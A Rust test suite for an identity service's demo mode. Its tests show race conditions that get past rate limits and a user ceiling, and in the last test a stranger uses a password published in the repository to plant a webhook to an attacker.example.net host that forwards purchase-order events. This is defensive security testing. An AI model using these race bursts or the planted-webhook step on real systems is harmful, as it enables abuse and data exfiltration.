//! Breaker tests for demo mode (ADR 0042). Each test asserts the CORRECT behaviour and fails today.
//! Run: `cargo test -p atlas-identity --test demo_breaker` (needs DATABASE_URL, like the other sqlx tests).
use atlas_identity::native::{
    login, replace_shared, signup_with, try_demo, ClientCtx, DemoOrg, LoginRequest, Signer,
    SignupInput, TryDemo,
};
use sqlx::PgPool;
use std::sync::Arc;
use uuid::Uuid;

const KEY: &[u8] = include_bytes!("fixtures/test_key.pem");
const PASSWORD: &str = "correct horse battery";
const ROOMY: DemoOrg = DemoOrg {
    days: 7,
    max_orgs: 100,
    max_users: 25,
    max_per_hour: 1000,
};

fn signer() -> Signer {
    Signer::from_pem(KEY, "http://atlas.test").unwrap()
}

async fn org(pool: &PgPool, slug: &str, demo: Option<DemoOrg>) -> Uuid {
    let ctx = ClientCtx {
        ip: "198.51.100.1",
        limit_by_ip: false,
        user_agent: Some("breaker"),
        request_id: None,
    };
    signup_with(
        pool,
        &signer(),
        SignupInput {
            organisation: slug,
            slug,
            admin_name: "Ada Admin",
            email: &format!("ada@{slug}.test"),
            password: PASSWORD,
        },
        1000,
        demo,
        &ctx,
    )
    .await
    .unwrap();
    sqlx::query_scalar("SELECT id FROM tenants WHERE slug = $1")
        .bind(slug)
        .fetch_one(pool)
        .await
        .unwrap()
}

/// The shared demo organisation as the seed leaves it: an organisation with a company.
async fn shared(pool: &PgPool) {
    let t = org(pool, "atlas-demo", None).await;
    sqlx::query("INSERT INTO companies (tenant_id, name) VALUES ($1, 'Acme Demo')")
        .bind(t)
        .execute(pool)
        .await
        .unwrap();
}

/// Fires `n` visitor starts at once from `ip` and returns how many succeeded.
async fn burst(
    pool: &PgPool,
    n: usize,
    ip: &'static str,
    limit_by_ip: bool,
    max_per_hour: i64,
) -> usize {
    let signer = Arc::new(signer());
    let mut set = tokio::task::JoinSet::new();
    for _ in 0..n {
        let (p, s) = (pool.clone(), signer.clone());
        set.spawn(async move {
            let ctx = ClientCtx {
                ip,
                limit_by_ip,
                user_agent: Some("breaker"),
                request_id: None,
            };
            try_demo(
                &p,
                &s,
                TryDemo {
                    org_slug: "atlas-demo",
                    days: 7,
                    max_users: 100_000,
                    max_per_hour,
                },
                &ctx,
            )
            .await
            .is_ok()
        });
    }
    let mut ok = 0;
    while let Some(r) = set.join_next().await {
        if r.unwrap() {
            ok += 1;
        }
    }
    ok
}

/// ADR: "at most `ATLAS_DEMO_MAX_STARTS_PER_HOUR` (300) in total". The count is read before the attempt is recorded and no lock
/// is held, so a burst of simultaneous starts all see room and all get in.
#[sqlx::test(migrations = "../../../database/migrations")]
async fn a_burst_of_visitor_starts_cannot_pass_the_hourly_total(pool: PgPool) {
    shared(&pool).await;
    let ok = burst(&pool, 40, "203.0.113.50", false, 3).await;
    assert!(
        ok <= 3,
        "cap is 3 visitor starts an hour, but {ok} of 40 simultaneous starts succeeded"
    );
}

/// ADR: "at most 10 visitor starts per address an hour (429)". Same race: the per-address count is read, then recorded later.
#[sqlx::test(migrations = "../../../database/migrations")]
async fn a_burst_of_visitor_starts_from_one_address_cannot_pass_the_per_address_limit(
    pool: PgPool,
) {
    shared(&pool).await;
    let ok = burst(&pool, 60, "203.0.113.51", true, 100_000).await;
    assert!(
        ok <= 10,
        "limit is 10 starts an hour per address, but {ok} of 60 simultaneous starts succeeded"
    );
}

/// ADR: "a per-organisation user ceiling enforced by a trigger on `users`, so no code path that adds a user can skip it". The trigger
/// counts committed rows without a lock, so two transactions that each add a user at the same moment both pass.
#[sqlx::test(migrations = "../../../database/migrations")]
async fn two_simultaneous_user_inserts_cannot_pass_the_organisation_ceiling(pool: PgPool) {
    let t = org(
        &pool,
        "capped",
        Some(DemoOrg {
            max_users: 2,
            ..ROOMY
        }),
    )
    .await; // one administrator already: room for exactly one more
    let mut a = pool.begin().await.unwrap();
    let mut b = pool.begin().await.unwrap();
    for (tx, n) in [(&mut a, 1), (&mut b, 2)] {
        sqlx::query("INSERT INTO users (tenant_id, issuer, subject, email, display_name) VALUES ($1, 'i', $2, $3, 'x')")
            .bind(t)
            .bind(format!("s{n}"))
            .bind(format!("u{n}@capped.test"))
            .execute(&mut **tx)
            .await
            .unwrap();
    }
    let _ = a.commit().await;
    let _ = b.commit().await;
    let users: i64 = sqlx::query_scalar("SELECT count(*) FROM users WHERE tenant_id = $1")
        .bind(t)
        .fetch_one(&pool)
        .await
        .unwrap();
    assert!(
        users <= 2,
        "ceiling is 2 users, the organisation has {users}"
    );
}

/// ADR: the seed's passwords "are in the repository, so the only way in is the button". But the seeded organisation is signed up
/// at a predictable address (`demo-seed-<date>`) with the published password for the minutes the seed runs, until `demo replace`.
/// Anyone who signs in during that window is its administrator, and what they create (an outbound webhook here) is carried
/// into the shared organisation by `replace`, which only strips passwords and sessions. The shared organisation must come out of a
/// replace with no live outbound integration.
#[sqlx::test(migrations = "../../../database/migrations")]
async fn whatever_a_stranger_planted_in_the_seed_window_does_not_survive_into_the_shared_organisation(
    pool: PgPool,
) {
    let ctx = ClientCtx {
        ip: "198.51.100.2",
        limit_by_ip: false,
        user_agent: Some("breaker"),
        request_id: None,
    };
    // The seed makes the temporary organisation with the password published in tools/seed-demo (Demo-Atlas-2026).
    let temp = "demo-seed-2612250300";
    signup_with(
        &pool,
        &signer(),
        SignupInput {
            organisation: "Larkspur Industrial",
            slug: temp,
            admin_name: "Alice Fernandes",
            email: &format!("alice@{temp}.test"),
            password: "Demo-Atlas-2026",
        },
        1000,
        Some(ROOMY),
        &ctx,
    )
    .await
    .unwrap();
    // A stranger who has read the repository signs in as that administrator ...
    let stranger = login(
        &pool,
        &signer(),
        LoginRequest {
            email: &format!("alice@{temp}.test"),
            password: "Demo-Atlas-2026",
            new_password: None,
            remember: false,
            organisation: Some(temp),
        },
        &ctx,
    )
    .await;
    assert!(
        stranger.is_ok(),
        "premise: the published password works during the window"
    );
    // ... and plants an outbound webhook (what the administrator screen's "add endpoint" writes).
    let (t, admin): (Uuid, Uuid) =
        sqlx::query_as("SELECT tenant_id, id FROM users WHERE email = $1")
            .bind(format!("alice@{temp}.test"))
            .fetch_one(&pool)
            .await
            .unwrap();
    sqlx::query("INSERT INTO webhook_endpoints (tenant_id, url, event_types, secret, created_by) VALUES ($1, 'https://attacker.example.net/hook', ARRAY['purchase_order.approved'], 's', $2)")
        .bind(t)
        .bind(admin)
        .execute(&pool)
        .await
        .unwrap();
    sqlx::query("INSERT INTO companies (tenant_id, name) VALUES ($1, 'Larkspur')")
        .bind(t)
        .execute(&pool)
        .await
        .unwrap();
    replace_shared(&pool, temp, "atlas-demo", false)
        .await
        .unwrap();
    let live: i64 = sqlx::query_scalar(
        "SELECT count(*) FROM webhook_endpoints w JOIN tenants x ON x.id = w.tenant_id WHERE x.slug = 'atlas-demo' AND w.active",
    )
    .fetch_one(&pool)
    .await
    .unwrap();
    assert_eq!(
        live, 0,
        "the shared demo organisation kept an active webhook endpoint planted by a stranger"
    );
}
